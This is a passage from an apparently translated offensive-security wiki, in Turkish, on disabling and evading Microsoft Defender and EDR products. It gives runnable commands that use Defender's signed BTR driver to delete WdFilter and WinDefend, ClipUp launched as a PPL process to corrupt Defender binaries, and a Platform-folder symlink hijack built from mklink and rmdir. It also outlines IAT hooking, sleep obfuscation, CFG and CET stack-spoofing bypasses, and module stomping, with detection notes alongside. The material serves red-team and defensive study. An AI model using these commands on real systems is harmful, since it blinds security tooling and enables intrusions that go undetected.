[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI), zincirin tamamını uygular: yerel Defender'dan `BTR.sys` dosyasını çıkarır, `<random>.sys:changelist` ve bir geri bildirim akışı oluşturur, zincirleme eylemleri serileştirir, sağlama toplamlarını hesaplar ve şifreler, hizmet kayıt defteri anahtarını doğrudan oluşturur, ardından `NtLoadDriver` çağrısını `-trigger now` için yapar veya `-trigger boot` için bunu sistem başlangıcında çalışan bir sürücü olarak bırakır. Kayıt defterini doğrudan hazırlamak, normal SCM `CreateServiceW` yolunu atlar ve bu nedenle hizmet yükleme Olay Kimliği 7045'i **oluşturmaz** . Önyükleme sırasında tetiklenen yapıtlar daha sonra `BTR_CLI.exe -cleanup <service_name>`.<sup>[[36]](#references)[[37]](#references)</sup> ile kaldırılabilir

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0` kullanılamaz; çünkü BTR, depolama yığını ve `SystemRoot` bağlantısı hazır olmadan `DriverEntry` içinden dosya G/Ç işlemleri gerçekleştirir. Bunun yerine `Start=1` ve yüksek öncelikli `Boot Bus Extender` grubu, 1. Aşamada çalışır: NTFS kullanılabilir durumdadır, ancak sistem başlangıcında çalışan birçok güvenlik sürücüsü ve kullanıcı modu EDR hizmeti henüz başlatılmamıştır. `WdFilter` gibi önyükleme başlangıç filtreleri zaten yüklenmiş olabilir; ancak BTR, sonraki başlangıçtan önce bunların ikili dosyalarını veya hizmet yapılandırmalarını kaldırabilir ve SCM bunları başlatmadan önce hizmet yürütülebilir dosyalarını silebilir. ELAM bu açığı kapatmaz; çünkü BTR, önyükleme başlangıcı değerlendirmesinden sonra çalışır ve geçerli bir Microsoft imzası taşır.<sup>[[36]](#references)</sup>

Birden fazla eylem tek bir işlemde yürütülür. PoC, sabit kodlanmış `\SystemRoot\Temp\BootClean.log` için Eylem 1'i başa ekler: BTR bu günlük dosyasını oluşturur, ardından kendi silme isteğini işleyip boşaltılmadan önce dosyayı kaldırır. Bu, kanıt miktarını azaltır; geri bildirimin `<random>.sys:<random>.dat` konumuna yerleştirilmesi ise sürücünün ve her iki akışın birlikte kaldırılmasına olanak tanır.<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>Yüksek sinyalli tespit korelasyonları

Yalnızca imzaya dayalı kurallar ve Microsoft'un savunmasız sürücü engelleme listesi, BTR'nin amaçlanan işlevlerinin kötüye kullanılmasını önlemez. Meşru Defender soyunu gelişigüzel bir başlatıcıdan ayırırken aşağıdaki davranışsal korelasyonları tercih edin.<sup>[[36]](#references)</sup>

- **Sysmon 15:** `.sys:changelist` oluşturulması, BTR hazırlama işlemlerinin tümünde görülür. Aynı `.sys` dosyasına eklenmiş bir `.dat` ADS'si özellikle şüphelidir; çünkü Defender genellikle geri bildirimi `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\` altına yerleştirir.
- **Sistem 7045 olmadan Sysmon 12/13:** `Args=...:changelist` ve `Group=Boot Bus Extender` içeren `HKLM\SYSTEM\CurrentControlSet\Services\<random>` öğesinin doğrudan oluşturulmasını, eşleşen bir SCM yükleme olayı olmamasıyla ilişkilendirin.
- **Sysmon 6 -> 23:** Bilinen bir BTR sürücüsünün Defender dışı bir soydan yüklenmesini ve ardından özellikle güvenlik ikili dosyalarında `System`/PID 4'e atfedilen dosya silinmesini ilişkilendirin.
- **Sysmon 11 -> 23:** `\SystemRoot\Temp\BootClean.log` dosyasının `System`/PID 4 tarafından kısa süre içinde oluşturulup silinmesini uyarı olarak bildirin.
- `SeLoadDriverPrivilege` atamasını/etkinleştirilmesini kısıtlayın ve denetleyin; bir güvenlik aracı sürücüsü `cmd.exe`, PowerShell veya bilinmeyen bir işlem tarafından hazırlanmışsa yalnızca Microsoft imzası güven için yeterli değildir.

## <span class="translation-source-anchor" id="lolbinlerle-avedrye-müdahale-etmek-için-protected-process-light-ppl-kötüye-kullanımı"></span><span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>LOLBIN'lerle AV/EDR'ye Müdahale Etmek İçin Protected Process Light (PPL) Özelliğini Kötüye Kullanma

Protected Process Light (PPL), yalnızca eşit veya daha yüksek koruma düzeyindeki süreçlerin birbirlerine müdahale edebilmesini sağlayan bir imzalayan/düzey hiyerarşisi uygular. Saldırgan açısından, PPL etkin bir ikili dosyayı meşru biçimde başlatabilir ve bağımsız değişkenlerini denetleyebilirseniz, günlük kaydı gibi zararsız işlevleri kısıtlı bir AV/EDR tarafından kullanılan korumalı dizinlere yazmak için PPL destekli bir ilkel.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

Bir sürecin PPL olarak çalışmasını sağlayanlar
- Hedef EXE (ve yüklenen tüm DLL'ler), PPL'yi destekleyen bir EKU ile imzalanmış olmalıdır.
- Süreç, şu bayraklarla CreateProcess kullanılarak oluşturulmalıdır: `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
- İkili dosyanın imzalayanıyla eşleşen uyumlu bir koruma düzeyi istenmelidir (ör. kötü amaçlı yazılımlara karşı koruma imzalayanları için `PROTECTION_LEVEL_ANTIMALWARE_LIGHT`, Windows imzalayanları için `PROTECTION_LEVEL_WINDOWS`). Yanlış düzeyler oluşturma işleminin başarısız olmasına neden olur.

PP/PPL ve LSASS korumasına ilişkin daha kapsamlı bir giriş için buraya da bakın:

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

Başlatıcı araçları
- Açık kaynaklı yardımcı: CreateProcessAsPPL (koruma düzeyini seçer ve bağımsız değişkenleri hedef EXE'ye iletir):
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- Kullanım kalıbı:

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

LOLBIN ilkeli: ClipUp.exe
- İmzalı sistem ikilisi `C:\Windows\System32\ClipUp.exe` kendi işlemini başlatır ve çağıranın belirttiği bir yola günlük dosyası yazmak için bir parametre kabul eder.
- PPL işlemi olarak başlatıldığında dosya yazma işlemi PPL koruması altında gerçekleşir.
- ClipUp, boşluk içeren yolları ayrıştıramaz; normalde korunan konumları belirtmek için 8.3 kısa yollarını kullanın.

8.3 kısa yol yardımcıları
- Kısa adları listeleyin: Her üst dizinde `dir /x` komutunu çalıştırın.
- cmd'de kısa yolu türetin: `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

İstismar zinciri (soyut)
1) PPL özellikli LOLBIN'i (ClipUp), bir başlatıcı (ör. CreateProcessAsPPL) kullanarak `CREATE_PROTECTED_PROCESS` ile başlatın.
2) Korumalı bir AV dizininde (ör. Defender Platform) dosya oluşturulmasını sağlamak için ClipUp günlük yolu bağımsız değişkenini iletin. Gerekirse 8.3 kısa adlarını kullanın.
3) Hedef ikili dosya çalışırken AV tarafından normalde açık/kilitli tutuluyorsa (ör. MsMpEng.exe), yazma işlemini AV başlamadan önce, önyükleme sırasında gerçekleştirmek üzere daha önce ve güvenilir biçimde çalışan bir otomatik başlatma hizmeti yükleyin. Önyükleme sırasını Process Monitor ile doğrulayın (önyükleme günlüğü).
4) Yeniden başlatmanın ardından, PPL koruması altındaki yazma işlemi AV ikili dosyalarını kilitlemeden önce gerçekleşir; böylece hedef dosya bozulur ve başlangıç engellenir.

Örnek çağrı (güvenlik için yollar gizlenmiş/kısaltılmıştır):

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

Notlar ve kısıtlamalar
- ClipUp'ın yazdığı içeriği, konumlandırma dışında denetleyemezsiniz; bu ilkel, içeriği hassas biçimde yerleştirmekten ziyade bozma amacıyla uygundur.
- Bir hizmeti yüklemek/başlatmak için yerel yönetici/SYSTEM yetkisi ve yeniden başlatma aralığı gerekir.
- Zamanlama kritik önem taşır: hedef dosya açık olmamalıdır; önyükleme sırasında çalıştırmak dosya kilitlerini önler.

Tespitler
- Özellikle standart dışı başlatıcılar tarafından üst işlem olarak başlatıldığında ve önyükleme sırasında, `ClipUp.exe` işleminin olağandışı bağımsız değişkenlerle oluşturulması.
- Şüpheli ikili dosyaları otomatik başlatacak ve Defender/AV'den önce düzenli olarak başlayacak şekilde yapılandırılmış yeni hizmetler. Defender'ın başlatılamamasından önceki hizmet oluşturma/değiştirme işlemlerini araştırın.
- Defender ikili dosyaları/Platform dizinleri üzerinde dosya bütünlüğü izleme; korumalı işlem bayraklarına sahip işlemlerin beklenmeyen dosya oluşturma/değiştirme işlemleri.
- ETW/EDR telemetrisi: `CREATE_PROTECTED_PROCESS` ile oluşturulan işlemleri ve AV dışı ikililerin anormal PPL düzeyi kullanımını arayın.

Azaltıcı önlemler
- WDAC/Kod Bütünlüğü: PPL olarak hangi imzalı ikili dosyaların ve hangi üst süreçlerin altında çalışabileceğini kısıtlayın; ClipUp'ın meşru bağlamlar dışındaki çağrılarını engelleyin.
- Hizmet güvenliği: otomatik başlatılan hizmetlerin oluşturulmasını/değiştirilmesini kısıtlayın ve başlatma sırası manipülasyonunu izleyin.
- Defender kurcalama korumasının ve erken başlatma korumalarının etkin olduğundan emin olun; ikili dosya bozulmasına işaret eden başlangıç hatalarını araştırın.
- Ortamınızla uyumluysa, güvenlik araçlarının bulunduğu birimlerde 8.3 kısa ad oluşturmayı devre dışı bırakmayı değerlendirin (kapsamlı biçimde test edin).

## <span class="translation-source-anchor" id="platform-sürüm-klasörü-symlink-hijacki-yoluyla-microsoft-defenderı-sabote-etme"></span><span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>Platform Sürüm Klasörü Sembolik Bağlantı Ele Geçirmesiyle Microsoft Defender'a Müdahale Etme

Windows Defender, çalışacağı platformu şu konumun altındaki alt klasörleri listeleyerek seçer:
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

Sözlüksel olarak en yüksek sürüm dizesine sahip alt klasörü (ör. `4.18.25070.5-0`) seçer ve ardından Defender hizmet süreçlerini buradan başlatır (hizmet/kayıt defteri yollarını buna göre günceller). Bu seçim, dizin yeniden ayrıştırma noktaları (sembolik bağlantılar) dâhil olmak üzere dizin girdilerine güvenir. Bir yönetici bundan yararlanarak Defender'ı saldırganın yazabildiği bir yola yönlendirebilir ve DLL yan yüklemesi yapabilir veya hizmetin çalışmasını aksatabilir.<sup>[[21]](#references)[[22]](#references)</sup>

Ön koşullar
- Yerel Yönetici (Platform klasörü altında dizin/sembolik bağlantı oluşturmak için gerekir)
- Yeniden başlatma veya Defender platformunun yeniden seçilmesini tetikleme olanağı (açılışta hizmet yeniden başlatılır)
- Yalnızca yerleşik araçlar gerekir (mklink)

Neden işe yarıyor?
- Defender kendi klasörlerine yazılmasını engeller; ancak platform seçimi dizin girdilerine güvenir ve hedefin korunan/güvenilir bir yola çözümlendiğini doğrulamadan sözlüksel olarak en yüksek sürümü seçer.

Adım adım (örnek)
1) Geçerli platform klasörünün yazılabilir bir kopyasını hazırlayın; ör. `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) Platform klasörünün içinde, klasörünüzü gösteren daha yüksek sürümlü bir dizin sembolik bağlantısı oluşturun:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) Seçimi tetikleyin (yeniden başlatma önerilir):
```cmd
shutdown /r /t 0
```
4) MsMpEng.exe'nin (WinDefend) yönlendirilen yoldan çalıştığını doğrulayın:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
Yeni süreç yolunun `C:\TMP\AV\` altında olduğunu ve hizmet yapılandırması/kayıt defterinin bu konumu yansıttığını görmeniz gerekir.

İstismar sonrası seçenekler
- DLL yan yükleme/kod yürütme: Defender'ın uygulama dizininden yüklediği DLL'leri bırakarak/değiştirerek Defender süreçlerinde kod yürütün. Yukarıdaki bölüme bakın: [DLL Yan Yükleme ve Proxy Kullanımı](#dll-sideloading--proxying).
- Hizmetin durdurulması/engellenmesi: Sürüm sembolik bağlantısını kaldırın; böylece sonraki başlatmada yapılandırılmış yol çözümlenemez ve Defender başlatılamaz:
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> Bu tekniğin tek başına ayrıcalık yükseltme sağlamadığını; yönetici hakları gerektirdiğini unutmayın.

## <span class="translation-source-anchor" id="pic-ile-apiiat-hooking--call-stack-spoofing-crystal-kit-tarzı"></span><span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>PIC ile API/IAT Kancalama + Çağrı Yığını Sahteciliği (Crystal Kit tarzı)

Kırmızı ekipler, çalışma zamanı kaçınma mekanizmalarını C2 implantından çıkarıp hedef modülün içine taşıyabilir; bunun için modülün İçeri Aktarma Adres Tablosu'na (IAT) kanca takar ve seçili API'leri saldırganın denetimindeki konumdan bağımsız koda (PIC) yönlendirir. Bu yaklaşım, kaçınma yöntemlerini birçok kitin sunduğu sınırlı API kümesinin (ör. CreateProcessA) ötesine taşır ve aynı korumaları BOF'lara ve istismar sonrası DLL'lere de genişletir.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Üst düzey yaklaşım
- Bir yansıtmalı yükleyici (başa eklenmiş veya eşlikçi) kullanarak hedef modülün yanına bir PIC blob'u yerleştirin. PIC kendi kendine yeterli ve konumdan bağımsız olmalıdır.
- Ana bilgisayar DLL'i yüklenirken IMAGE_IMPORT_DESCRIPTOR yapısını tarayın ve hedeflenen içeri aktarmaların (ör. CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc) IAT girdilerini ince PIC sarmalayıcılara yönlendirecek şekilde yamalayın.
- Her PIC sarmalayıcısı, gerçek API adresine son çağrıyı yapmadan önce kaçınma işlemlerini yürütür. Yaygın kaçınma yöntemleri şunlardır:
  - Çağrı öncesinde belleği maskeleme/maskelemeyi kaldırma (ör. işaretçi bölgelerini şifreleme, RWX→RX, sayfa adlarını/izinlerini değiştirme), ardından çağrı sonrasında eski hâline döndürme.
  - Çağrı yığını sahteciliği: Zararsız görünen bir yığın oluşturun ve hedef API'ye geçiş yapın; böylece çağrı yığını analizi beklenen çerçeveleri çözümler.<sup>[[9]](#references)</sup>
- Uyumluluk için bir arayüz dışa aktarın; böylece bir Aggressor betiği (veya eşdeğeri), Beacon, BOF'lar ve istismar sonrası DLL'ler için hangi API'lere kanca takılacağını kaydedebilir.

Burada neden IAT kancalama kullanılıyor?
- Kancalanan içeri aktarmayı kullanan her türlü kodda çalışır; araç kodunu değiştirmeyi veya belirli API'leri aracı olarak kullanması için Beacon'a güvenmeyi gerektirmez.
- İstismar sonrası DLL'leri kapsar: LoadLibrary* kancalanarak modül yüklemeleri (ör. System.Management.Automation.dll, clr.dll) yakalanabilir ve bu modüllerin API çağrılarına aynı maskeleme/yığın kaçınma yöntemi uygulanabilir.
- CreateProcessA/W'yi sarmalayarak, çağrı yığınına dayalı tespitlere karşı süreç başlatan istismar sonrası komutların güvenilir biçimde kullanılmasını sağlar.

Asgari IAT kancası taslağı (x64 C/C++ sözde kodu)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
Notlar
- Yamayı yeniden yer değiştirmeler/ASLR sonrasında ve içeri aktarma ilk kez kullanılmadan önce uygulayın. TitanLdr/AceLdr gibi yansıtmalı yükleyiciler, yüklenen modülün DllMain'i sırasında kancalama örnekleri sunar.
- Sarmalayıcıları küçük ve PIC ile uyumlu tutun; yamalamadan önce yakaladığınız özgün IAT değerini kullanarak veya LdrGetProcedureAddress üzerinden gerçek API'yi çözümleyin.
- PIC için RW → RX geçişleri kullanın ve yazılabilir+yürütülebilir sayfaları açık bırakmaktan kaçının.

Çağrı yığını sahteciliği taslağı
- Draugr tarzı PIC taslakları sahte bir çağrı zinciri oluşturur (zararsız modüllerdeki dönüş adresleri) ve ardından gerçek API'ye geçiş yapar.
- Bu, Beacon/BOF'lardan hassas API'lere yapılan çağrılarda kanonik yığınlar bekleyen tespitleri etkisiz kılar.
- API önsözünden önce beklenen çerçevelere girmek için yığın kesme/yığın dikme teknikleriyle birlikte kullanın.

Operasyonel entegrasyon
- PIC ve kancaların DLL yüklenirken otomatik olarak başlatılması için yansıtmalı yükleyiciyi post-ex DLL'lerin başına ekleyin.
- Hedef API'leri kaydetmek için bir Aggressor betiği kullanın; böylece Beacon ve BOF'lar kod değişikliği olmadan aynı kaçınma yolundan şeffaf biçimde yararlanır.

Algılama/DFIR değerlendirmeleri
- IAT bütünlüğü: görüntü dışı (yığın/anonim) adreslere çözümlenen girdiler; içe aktarma işaretçilerinin düzenli olarak doğrulanması.
- Yığın anomalileri: yüklenmiş görüntülere ait olmayan dönüş adresleri; görüntü dışı PIC'ye ani geçişler; tutarsız RtlUserThreadStart soy zinciri.
- Yükleyici telemetrisi: IAT'ye işlem içinden yazmalar, içe aktarma thunk'larını değiştiren erken DllMain etkinliği, yükleme sırasında beklenmedik RX bölgelerinin oluşturulması.
- Görüntü yükleme kaçınması: LoadLibrary* kancasını kullanıyorsanız, bellek maskeleme olaylarıyla ilişkili şüpheli otomasyon/clr derleme yüklemelerini izleyin.

İlgili yapı taşları ve örnekler
- Yükleme sırasında IAT yamalaması yapan yansıtmalı yükleyiciler (örn. TitanLdr, AceLdr)
- Bellek maskeleme kancaları (örn. simplehook) ve yığın kesen PIC (stackcutting)
- PIC çağrı yığını sahteciliği saplamaları (örn. Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>İçe Aktarma Sırasında IAT Kancalama + Uyku Gizleme (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="resident-pico-aracılığıyla-import-time-iat-hookları"></span><span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>Yerleşik bir PICO üzerinden içe aktarma sırasında IAT kancaları

Yansıtmalı bir yükleyiciyi denetliyorsanız, kancaları **sırasında** `ProcessImports()` içe aktarımlarına uygulayabilirsiniz. Bunun için yükleyicinin `GetProcAddress` işaretçisini, önce kancaları denetleyen özel bir çözümleyiciyle değiştirin:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- Geçici yükleyici PIC'si kendini serbest bıraktıktan sonra da varlığını sürdüren bir **yerleşik PICO** (kalıcı PIC nesnesi) oluşturun.
- Yükleyicinin içe aktarma çözümleyicisinin üzerine yazan bir `setup_hooks()` işlevini dışa aktarın (örn. `funcs.GetProcAddress = _GetProcAddress`).
- `_GetProcAddress` içinde sıra numaralı içe aktarmaları atlayın ve `__resolve_hook(ror13hash(name))` gibi karma tabanlı bir kanca araması kullanın. Bir kanca varsa onu döndürün; yoksa gerçek `GetProcAddress` işlevine devredin.
- Kanca hedeflerini, Crystal Palace `addhook "MODULE$Func" "hook"` girdileriyle bağlantı zamanında kaydedin. Kanca, yerleşik PICO'nun içinde bulunduğundan geçerliliğini korur.

Böylece yükleme sonrasında yüklenen DLL'nin kod bölümüne yama uygulamadan **içe aktarma sırasında IAT yönlendirmesi** yapılır.

### <span class="translation-source-anchor" id="hedef-peb-walking-kullanıyorsa-hooklanabilir-importları-zorlamak"></span><span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>Hedef PEB taraması kullandığında kancalanabilir içe aktarmaları zorlamak

İçe aktarma sırasındaki kancalar yalnızca işlev hedefin IAT'sinde gerçekten bulunuyorsa devreye girer. Bir modül API'leri PEB taraması + karma yoluyla çözümlüyorsa (içe aktarma girdisi yoksa), yükleyicinin `ProcessImports()` yolu bu işlevi görecek şekilde gerçek bir içe aktarmayı zorlayın:

- Karmalanmış dışa aktarma çözümlemesini (örn. `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`), `&WaitForSingleObject` gibi doğrudan bir başvuruyla değiştirin.
- Derleyici bir IAT girdisi oluşturur ve yansıtmalı yükleyici içe aktarımları çözümlerken araya girilmesini sağlar.

### <span class="translation-source-anchor" id="sleep-patchlemeden-ekko-tarzı-sleepidle-obfuscation"></span><span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>`Sleep()` üzerinde yama yapmadan Ekko tarzı uyku/boşta kalma gizleme

`Sleep` üzerinde yama yapmak yerine, implantın kullandığı **gerçek bekleme/IPC temel öğelerini** yakalayın (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`). Uzun beklemelerde, boşta kalma sırasında bellekteki görüntüyü şifreleyen Ekko tarzı bir gizleme zinciriyle çağrıyı sarmalayın:<sup>[[31]](#references)[[27]](#references)</sup>

- Tamamı hazırlanmış `CONTEXT` çerçeveleriyle `NtContinue` çağıran bir geri çağırım dizisi zamanlamak için `CreateTimerQueueTimer` kullanın.
- Tipik zincir (x64): görüntüyü `PAGE_READWRITE` olarak ayarlayın → eşlenmiş görüntünün tamamında `advapi32!SystemFunction032` üzerinden RC4 ile şifreleyin → engelleyici beklemeyi gerçekleştirin → RC4 ile şifre çözün → PE bölümlerini dolaşarak **bölüm başına izinleri geri yükleyin** → tamamlandığını bildirin.
- `RtlCaptureContext` bir şablon `CONTEXT` sağlar; bunu birden çok çerçeveye kopyalayın ve her adımı çağırmak için yazmaçları (`Rip/Rcx/Rdx/R8/R9`) ayarlayın.

Operasyonel ayrıntı: uzun beklemelerde (ör. `WAIT_OBJECT_0`) “başarılı” döndürün; böylece görüntü maskelenmişken çağıran yürütmeye devam eder. Bu yöntem, boşta kalma aralıklarında modülü tarayıcılardan gizler ve klasik “yama uygulanmış `Sleep()`” imzasını önler.

Tespit fikirleri (telemetri tabanlı)
- `CreateTimerQueueTimer` geri çağırımlarının `NtContinue`'e yöneldiği ani kümeler.
- Büyük, bitişik ve görüntü boyutundaki arabelleklerde kullanılan `advapi32!SystemFunction032`.
- Geniş bir aralıkta `VirtualProtect` kullanımı ve ardından özel bölüm başına izinlerin geri yüklenmesi.

### <span class="translation-source-anchor" id="sleep-obfuscation-gadgetları-için-runtime-cfg-kaydı"></span><span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>Uyku gizleme araçları için çalışma zamanında CFG kaydı

CFG etkin hedeflerde, `jmp [rbx]` veya `jmp rdi` gibi işlev ortasındaki bir araca yapılan ilk dolaylı sıçrama, araç modülün CFG meta verilerinde bulunmadığından genellikle işlemin `STATUS_STACK_BUFFER_OVERRUN` ile çökmesine yol açar. Ekko/Kraken tarzı zincirleri güçlendirilmiş işlemlerde çalışır durumda tutmak için:<sup>[[30]](#references)</sup>

- Zincirin kullandığı her dolaylı hedefi `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` ve `CFG_CALL_TARGET_VALID` girdileriyle kaydedin.
- Yüklü görüntülerin (`ntdll`, `kernel32`, `advapi32`) içindeki adresler için `MEMORY_RANGE_ENTRY`, **görüntü tabanında** başlamalı ve **görüntünün tamamını** kapsamalıdır.
- Elle eşlenmiş/PIC/stomp edilmiş bölgeler için bunun yerine **ayırma tabanını** ve ayırma boyutunu kullanın.
- Yalnızca dağıtım aracını değil, dolaylı olarak ulaşılan dışa aktarımları da (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, bekleme/olay sistem çağrıları) ve dolaylı hedef hâline gelecek saldırgan denetimindeki tüm yürütülebilir bölümleri işaretleyin.

Bu, ROP/JOP tarzı uyku zincirlerini “yalnızca CFG olmayan işlemlerde çalışır” durumundan çıkarıp `explorer.exe`, tarayıcılar, `svchost.exe` ve `/guard:cf` ile derlenmiş diğer uç noktalar için yeniden kullanılabilir bir temel öğeye dönüştürür.

### <span class="translation-source-anchor" id="uyuyan-threadler-için-cet-safe-stack-spoofing"></span><span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>Uyuyan iş parçacıkları için CET güvenli yığın sahteciliği

`CONTEXT`'in tamamen değiştirilmesi dikkat çeker ve CET Shadow Stack sistemlerinde sorunlara yol açabilir; çünkü sahte bir `Rip` yine de donanımsal gölge yığınla eşleşmelidir. Uyku sırasında daha güvenli bir maskeleme yöntemi şöyledir:<sup>[[30]](#references)</sup>

- Aynı işlemdeki başka bir iş parçacığını seçin ve `NtQueryInformationThread` aracılığıyla onun `NT_TIB` / TEB yığın sınırlarını (`StackBase`, `StackLimit`) okuyun.
- Geçerli iş parçacığının gerçek TEB/TIB'sini yedekleyin.
- Gerçek uyku bağlamını `GetThreadContext` ile yakalayın.
- Sahte bağlamın içine **yalnızca** gerçek `Rip` değerini kopyalayın; sahte `Rsp`/yığın durumunu olduğu gibi bırakın.
- Uyku penceresi boyunca, yığın izleyicilerinin geçerli bir yığın aralığında çözümleme yapmasını sağlamak için sahte iş parçacığının `NT_TIB` yapısını geçerli TEB'ye kopyalayın.
- Bekleme sona erdikten sonra özgün TIB'yi ve iş parçacığı bağlamını geri yükleyin.

Bu, TEB yığın meta verilerine güvenerek çözümlemeleri doğrulayan EDR yığın izleyicilerini yanıltırken CET ile tutarlı bir komut işaretçisini korur.

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>APC tabanlı alternatif: Kraken Mask

Zamanlayıcı kuyruğu dağıtımı fazla belirgin bir imzaya sahipse, aynı uyku-şifreleme-sahteleme-geri yükleme dizisi, kuyruğa alınmış APC'ler kullanılarak askıya alınmış bir yardımcı iş parçacığından yürütülebilir:<sup>[[27]](#references)</sup>

- Giriş noktası olarak `NtTestAlert` kullanarak bir yardımcı iş parçacığı oluşturun.
- Hazırlanan `CONTEXT` çerçevelerini/APC'lerini `NtQueueApcThread` ile kuyruğa alın ve `NtAlertResumeThread` ile kuyruğu boşaltın.
- Varsayılan 64 KB iş parçacığı yığınını tüketmemek için zincir durumunu yardımcı yığını yerine yığında saklayın.
- Başlangıç olayını atomik olarak işaretleyip engellemek için `NtSignalAndWaitForSingleObject` kullanın.
- Bir tarayıcının kısmen geri yüklenmiş bir yığını yakalayabileceği yarış penceresini daraltmak için TIB'yi/bağlamı geri yüklemeden önce ana iş parçacığını askıya alın (`NtSuspendThread` → geri yükleme → `NtResumeThread`).

Bu yöntem, aynı RC4 maskeleme ve yığın sahteleme hedeflerini korurken `CreateTimerQueueTimer` + `NtContinue` imzasını yardımcı iş parçacığı/APC imzasıyla değiştirir.

Ek tespit fikirleri
- Uyku, bekleme veya APC dağıtımından kısa süre önce `NtSetInformationVirtualMemory` ile `VmCfgCallTargetInformation` kullanılması.
- `GetThreadContext`/`SetThreadContext` çağrılarının `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` veya `ConnectNamedPipe` çevresinde kullanılması.
- `NtQueryInformationThread` çağrısının ardından geçerli iş parçacığının TEB/TIB yığın sınırlarına doğrudan yazılması.
- Dolaylı olarak `SystemFunction032`, `VirtualProtect` veya bölüm izinlerini geri yükleme yardımcılarına ulaşan `NtQueueApcThread`/`NtAlertResumeThread` zincirleri.
- İmzalı modüller içinde dağıtım pivotları olarak `FF 23` (`jmp [rbx]`) veya `FF E7` (`jmp rdi`) gibi kısa gadget imzalarının tekrar tekrar kullanılması.


## <span class="translation-source-anchor" id="precision-module-stomping"></span>Hassas Modül Ezme

Modül ezme, bariz özel yürütülebilir bellek ayırmak veya yeni bir gözden çıkarılabilir DLL yüklemek yerine, **hedef sürecin içinde önceden eşlenmiş bir DLL'nin `.text` bölümünden** yükleri yürütür. Üzerine yazılacak hedef, sürecin hâlâ ihtiyaç duyduğu kod yollarını bozmadan yükü barındırabilecek **yüklü, disk destekli bir imaj** olmalıdır.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>Güvenilir hedef seçimi

`uxtheme.dll` veya `comctl32.dll` gibi yaygın modülleri gelişigüzel ezmek güvenilir değildir: DLL uzak süreçte yüklü olmayabilir ve kod bölgesi çok küçükse süreç çöker. Daha güvenilir bir iş akışı şöyledir:

1. Hedef işlemin modüllerini listeleyin ve hâlihazırda yüklenmiş DLL’lerden oluşan **yalnızca adları içeren bir dahil etme listesi** tutun.
2. Önce yükü oluşturun ve **tam bayt boyutunu** kaydedin.
3. Diskteki aday DLL’leri tarayın ve PE bölümündeki **`.text` `Misc_VirtualSize`** değerini yükün boyutuyla karşılaştırın. Bu değer dosya boyutundan daha önemlidir; çünkü yürütülebilir bölümün **belleğe eşlendiğindeki** boyutunu yansıtır.
